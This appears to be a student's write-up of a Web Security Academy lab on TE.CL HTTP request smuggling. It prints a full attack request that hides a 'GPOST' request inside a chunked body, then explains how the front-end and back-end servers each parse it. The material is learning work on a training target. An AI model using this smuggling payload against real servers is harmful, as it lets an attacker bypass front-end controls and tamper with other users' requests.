# TE.CL Lab exercise
>[!TIP] GOAL: Smuggle a request to the back-end server, so that the next request processed by the back-end server appears to use the method GPOST

### Attack Request
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
\r\n
5c\r\n
GPOST / HTTP/1.1\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 11\r\n
\r\n
x=1\r\n
0\r\n
\r\n
```
Front-end:
- Reads `Transfer-Encoding: chunked`
- Then `5c` in `hex` which is the chunk:
```
GPOST / HTTP/1.1\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 11\r\n
\r\n
x=1
```
>[!IMPORTANT] Only until the end of the content, without line feed: \r\n

Back-end:
- First reads `Content-Length: 4` with content `5c\r\n`
- The rest starting from `GPOST` and the rest will be smuggled
- The smuggled request has a `Content-Length: 11` where `10` is the length of the body content `+ 1`
### Normal Request
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 7
\r\n
foo=bar
```